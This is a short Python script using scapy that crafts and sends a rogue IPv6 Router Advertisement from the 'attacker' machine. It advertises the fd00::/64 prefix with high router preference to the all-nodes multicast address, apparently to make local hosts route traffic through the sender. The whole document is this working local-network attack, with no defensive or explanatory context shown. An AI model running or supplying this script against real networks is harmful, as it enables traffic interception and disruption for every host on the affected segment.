from scapy.all import *

# Get the attacker's MAC and Link-Local address automatically
my_mac = get_if_hwaddr("eth0")
my_ll = [x[0] for x in in6_getifaddr() if x[2] == "eth0" and x[0].startswith("fe80")][0]

dest_mac = "33:33:00:00:00:01"
dest_ip = "ff02::1"

print(f"Attacker Link-Local: {my_ll}")
print("Crafting fake Router Advertisement...")

# Build the packet
pkt = (
    Ether(src=my_mac, dst=dest_mac) /
    IPv6(src=my_ll, dst=dest_ip) /                       # Use Link-Local, not fd00::30!
    ICMPv6ND_RA(chlim=64, routerlifetime=1800, prf=0x08) / # prf=0x08 means HIGH preference!
    ICMPv6NDOptPrefixInfo(prefix="fd00::", prefixlen=64, L=1, A=1)
)

sendp(pkt, iface="eth0", count=3)
print("Rogue RA sent!")
